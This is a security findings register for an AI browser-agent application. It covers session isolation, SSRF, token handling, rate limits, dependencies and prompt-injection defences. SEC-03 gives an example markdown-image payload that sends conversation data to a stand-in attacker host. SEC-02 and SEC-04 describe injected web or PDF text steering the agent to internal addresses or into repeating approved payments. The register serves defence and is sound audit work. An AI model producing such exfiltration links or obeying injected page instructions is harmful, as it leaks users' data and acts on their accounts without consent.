# Direct Act — Security Findings Register
Audit date: 2026-12-06 · Scope: whole repository (backend/, frontend/, start.ps1, dependency manifests, git history).
Status legend: CONFIRMED = reproduced from code/tests · POTENTIAL = plausible, not reproduced · N/A = not applicable.
Remediation: FIXED+VERIFIED (code changed and a test proves it) · PARTIAL · ACCEPTED (residual risk).
CVSS: CVSS 4.0 vectors are given only where the preconditions are clear; otherwise "not scored" (no invented scores).

---
## SEC-01 — Chrome sessions shared between Direct Act accounts  (P0)
- Category: Access control / browser session isolation · Layer: Chrome & browser · Severity: **Critical** · Confidence: High · Status: CONFIRMED
- Component: PersistentBrowserSessionManager · Files: `backend/app/services/browser_session.py` (`managed_profile_dir`, `connect`, `_open`, `page_for_session`, `status`, `close_browser`), `api/routes/chrome.py`
- Root cause: the managed Chrome user-data dir and the CDP connection were keyed by Chrome profile id only (`chrome-profiles/<slug>`, `_connections[profile_id]`). Authorization is per Direct Act user, but the browser behind it was shared.
- Attack: any second account on the same backend (registration is open; any local process can reach 127.0.0.1:8000) authorizes the same profile name → receives the first user's already signed-in Chrome window, its cookies-backed sessions and tabs, and can run tasks in it.
- Preconditions: a second account (trivial). Impact: full takeover of the victim's authenticated web sessions (mail, banking …) through the agent.
- Evidence: code review; regression test `test_accounts_never_share_a_chrome_profile_session` failed on the old layout.
- Existing mitigation: none. Missing control: per-user browser isolation.
- Fix: directory `chrome-profiles-v2/u-<sha256(user)[:16]>/<slug>` (0700), connection/lock/tab keys `(user, profile)`; legacy dirs adopted only when exactly one user authorized that profile (`_adopt_legacy_dir`), otherwise left untouched.
- Complexity: Medium · Tests: `tests/test_browser_session.py::test_accounts_never_share_a_chrome_profile_session`, `::test_legacy_profile_dir_adopted_only_by_its_single_owner`, real-Chrome `test_browser_real_chrome.py`.
- Remediation: **FIXED+VERIFIED**. CVSS 4.0: AV:L/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:N/SC:H/SI:H/SA:N (local, low-privilege account).

## SEC-02 — Agent can be steered into the local network / cloud metadata (SSRF-style)  (P1)
- Category: SSRF / excessive agency · Layer: Network & navigation · Severity: High · Confidence: High · Status: CONFIRMED
- Files: `services/security_guard.py:124-156` (scheme + keyword list only), `services/browser/actions.py` (navigate/new_tab/read_document; `max_redirects=5`), `services/browser/agent.py`
- Root cause: URL policy allowed any http(s) host; `read_document` fetched with the browser's network stack and followed redirects; clicks could land anywhere.
- Attack: a web page or PDF (indirect prompt injection) tells the planner to open `http://192.168.1.1/…`, `http://localhost:…/admin` or `http://169.254.169.254/latest/meta-data/`, or a link/redirect does it; content is read back into the conversation/memory.
- Impact: access to router/NAS/dev services on the user's LAN and, on cloud hosts, instance credentials.
- Fix: new `services/browser/network_policy.py` — BLOCK metadata/link-local/unspecified/multicast/reserved (incl. decimal/hex/shorthand IPv4 and IPv4-mapped IPv6); CONFIRM loopback/private/CGNAT/ULA/local names unless the user's own instruction names the host; DNS resolution check; enforced in `action_policy.classify_action` (DENY/CONFIRM), the agent (resolved check), the executor (`guard_destination`), `read_document` (manual redirect loop, every hop checked) and after clicks (`_contain_internal_navigation` goes back).
- Tests: `tests/test_security.py` (24 parametrized cases + policy), real Chrome `test_interactions_real.py::test_click_into_local_network_is_undone`, `test_documents_real.py::test_document_fetch_never_follows_redirects_into_metadata`.
- Remediation: **FIXED+VERIFIED** (residual: DNS rebinding, see SEC-18). Not scored.

## SEC-03 — Markdown images enable zero-click data exfiltration from model output  (P1)
- Category: LLM05 improper output handling · Layer: Frontend · Severity: High · Confidence: High · Status: CONFIRMED
- Files: `frontend/src/features/workspace/Markdown.jsx` (react-markdown default renders `<img>`)
- Attack: injected page text makes the summary contain `![x](https://attacker/?d=<conversation data>)`; the browser fetches it automatically.
- Fix: images rendered as text, only http(s)/mailto links, raw HTML skipped; production CSP `img-src 'self' data: blob:`.
- Tests: `frontend/src/lib/__tests__/markdown.test.js` (3). Remediation: **FIXED+VERIFIED**.

## SEC-04 — Approval of a consequential in-page action was reusable within a task  (P1)
- Category: Authorization / replayable approval · Layer: Action authorization · Severity: High · Confidence: High · Status: CONFIRMED
- Files: `services/browser/agent.py` `_perform` (`ctx.approved` set never consumed)
- Attack/impact: user approves one "Send"/"Pay"; a second identical action on the same page (e.g. after injected instruction "send it again to …") executes without asking.
- Fix: approvals are single-use — consumed after the action succeeds (kept only for retry after failure).
- Test: real Chrome `test_browser_agent_real.py::test_approval_is_single_use_for_repeated_consequential_actions`. Remediation: **FIXED+VERIFIED**.

## SEC-05 — JWT sent in the WebSocket URL  (P1)
- Category: Sensitive data exposure (CWE-598) · Layer: API/WebSocket · Severity: Medium · Status: CONFIRMED
- Files: `api/routes/websocket.py` (`?token=`), `frontend/src/lib/socket.js`
- Impact: token captured in uvicorn access logs, proxy logs, crash reports. Fix: token in `Sec-WebSocket-Protocol: directact.v1, <jwt>`; server echoes `directact.v1`; `?token=` kept only for backward compatibility. Also added an Origin check (cross-site WebSocket hijacking defence): only configured app origins or the backend's own origin.
- Tests: `test_security.py::test_websocket_token_via_subprotocol_and_origin_checks`. Remediation: **FIXED+VERIFIED**.

## SEC-06 — No rate limiting (password guessing, resource abuse)  (P1)
- Category: API4 unrestricted resource consumption / brute force · Severity: Medium · Status: CONFIRMED
- Files: `api/routes/auth.py`, `api/routes/websocket.py`
- Fix: `core/rate_limit.py`; login 30/5 min per IP + lockout after 8 failures per account for 15 min; register 10/h per IP; WebSocket 120 frames/min and 20 instructions/min per user.
- Tests: `test_login_lockout_after_repeated_failures`, `test_registration_is_rate_limited`, `test_rate_limiter_window`. Remediation: **FIXED+VERIFIED**.

## SEC-07 — Document parsing blocks the event loop; downloads unbounded  (P2)
- Category: DoS / unsafe file handling · Severity: Medium · Status: CONFIRMED
- Files: `services/browser/actions.py` (`extract_document` called synchronously), `documents.py`
- Fix: `extract_document_async` (thread + 45 s timeout), per-page text cap, pypdf pinned to 7.2.0 (built-in decompression limits), downloads capped at 200 MB, files 0600 in 0700 dirs; executables already refused.
- Tests: `test_document_parsing_is_time_limited`, real-Chrome document tests. Remediation: **FIXED+VERIFIED**.

## SEC-08 — Vulnerable / unmaintained dependencies  (P2)
- Backend (pip-audit): python-jose 3.3.0 (CVE-2024-33663, CVE-2024-33664, CVE-2024-29370, CVE-2026-85394; not exploitable as configured — HS256 pinned, no JWE — but unmaintained, pulls ecdsa CVE-2024-23342), protobuf 4.25.9 (CVE-2026-0994 via google-generativeai).
- Frontend (npm audit): axios, react-router(-dom), vite, follow-redirects, nanoid, postcss, source-map-js; dev-only vitest/tinypool/@vitest/mocker.
- Fix: python-jose → PyJWT 2.15.1; google-generativeai 0.8.5 + protobuf 5.29.6; pypdf pinned; `npm audit fix` + vitest 5.1.2; ranges raised to fixed versions.
- Verification: `pip-audit -r requirements.txt` → no known vulnerabilities; `npm audit` → 0. Remediation: **FIXED+VERIFIED**.

## SEC-09 — Missing security headers / CSP / clickjacking protection  (P2)
- Files: `app/main.py`, `frontend/index.html`, `vite.config.js`
- Fix: `core/security_headers.py` (nosniff, X-Frame-Options DENY, Referrer-Policy, COOP, Permissions-Policy, CSP per path: API `default-src 'none'`, SPA policy with `frame-ancestors 'none'`, Cache-Control no-store on API); production build injects a strict CSP meta (no inline scripts — theme init moved to `/theme-init.js`).
- Tests: `test_security_headers`; e2e under CSP with 0 console errors. Remediation: **FIXED+VERIFIED**.

## SEC-10 — Keyword URL blocklist gives false assurance  (P3)
- `security_guard.py:128` ("malicious", "phishing", …) — trivially bypassed. Kept (harmless) but no longer relied on; real controls are SEC-02 + scheme policy. Remediation: **ACCEPTED/documented**.

## SEC-11 — Untrusted web/document text not delimited in prompts  (P2)
- Category: LLM01 indirect prompt injection · Files: `agent.py` `_planner_prompt`, `_verify_done`; `memory_context.py`
- Fix: page snapshot, history and remembered extractions wrapped in `<untrusted_*>` blocks with look-alike delimiters stripped; explicit rule that only TASK and user replies are instructions. Deterministic policy (SEC-02/04, existing CONFIRM/USER_ONLY/DENY) remains the real control.
- Test: `test_page_instructions_are_fenced_as_untrusted`. Remediation: **FIXED+VERIFIED** (residual: prompt injection cannot be fully prevented — see residual risks).

## SEC-12 — Internal exception text returned to clients  (P3)
- `websocket.py` sent `str(orch_err)`. Fix: generic message, details only in server log. **FIXED** (code review).

## SEC-13 — Unbounded WebSocket payloads  (P2)
- Fix: frames > 64 000 chars rejected; instructions > 8 000 chars refused; non-object JSON rejected; `target_engine` whitelisted. Test: `test_oversized_chat_message_is_refused`. **FIXED+VERIFIED**.

## SEC-14 — Default bind host 0.0.0.0 (config)  (P3)
- `core/config.py:26` (bandit B104). start.ps1 already binds 127.0.0.1. Fix: default 127.0.0.1. **FIXED** (bandit clean).

## SEC-15 — Weak password policy, login timing difference  (P3)
- Fix: new passwords ≥ 8 chars (frontend + backend), dummy bcrypt check for unknown e-mails, identical errors. Registration still reports duplicate e-mail (usability; rate-limited). Test: `test_password_policy_and_generic_errors`. **FIXED+VERIFIED**.

## SEC-16 — Tokens not revocable; stored in localStorage  (P2)
- Fix: `users.token_version` (additive migration), carried as `tv` claim; `POST /auth/logout` revokes all tokens; Settings → Sign out calls it. Tokens also require `exp`/`sub`, algorithm pinned. localStorage storage remains (XSS surface reduced by CSP + safe rendering) → residual.
- Tests: `test_logout_revokes_existing_tokens_everywhere`, `test_jwt_validation_rejects_forged_and_unsafe_tokens`. **PARTIAL (revocation FIXED+VERIFIED; storage ACCEPTED)**.

## SEC-17 — Unauthenticated local CDP endpoint  (POTENTIAL, P3)
- Chrome exposes CDP on 127.0.0.1:<random port> with no authentication; any process of the same OS user can attach. Mitigations in place: separate user-data dir (Chrome 136+ requirement; different encryption key), loopback only, random port, per-user dirs (0700). Cannot be fully fixed without `--remote-debugging-pipe` architecture. **ACCEPTED** (see residual risks).

## SEC-18 — DNS rebinding / TOCTOU on navigation checks  (POTENTIAL, P3)
- The policy resolves names once; Chrome resolves again. Mitigated by post-navigation containment (SEC-02) for clicks. **ACCEPTED**.

## SEC-19 — Frontend run by the Vite dev server in start.ps1  (P3)
- Dev server is not a production server (several 2026 Vite advisories were dev-server file-read issues). Vite upgraded to 8.4.1, bound to 127.0.0.1. Recommendation: serve `frontend/dist` from the backend for production. **PARTIAL**.

## SEC-20 — Action log stored raw instructions (possible secrets at rest)  (P3)
- `orchestrator._log_action` now applies the memory redactor (passwords, card numbers, codes, tokens). **FIXED** (redactor unit-tested in test_memory.py / test_security.py).

---
## Verified as not vulnerable (N/A)
| Area | Evidence |
|---|---|
| SQL injection | ORM parameterisation everywhere; FTS5 query terms quoted and parameter-bound (`memory_service.search`). |
| Object-level authorization (sessions, messages, actions, memory, artifacts) | Ownership checks in every route; tests `test_user_isolation`, memory API cross-user tests, WS 4003 on foreign session. |
| XSS via raw HTML | No `dangerouslySetInnerHTML`; markdown `skipHtml`; React escaping. |
| CSRF | Bearer header auth, no cookies. |
| CORS | Explicit origins (no `*`). |
| File upload / path traversal | No upload endpoint; artifact names sanitized, files served only by DB id after owner check. |
| HITL replay / wrong task / stale ids | Server binds reply to intervention_id + session + user + task, rejects stale/duplicate/expired (tests in test_hitl_manager.py). |
| Credentials | Agent never types passwords/card data/codes (USER_ONLY); no cookie/password extraction anywhere; secrets scan of git history: 0 hits. |
| JWT signing secret | Generated per install (0600 file), weak defaults refused (test_config_secret.py). |
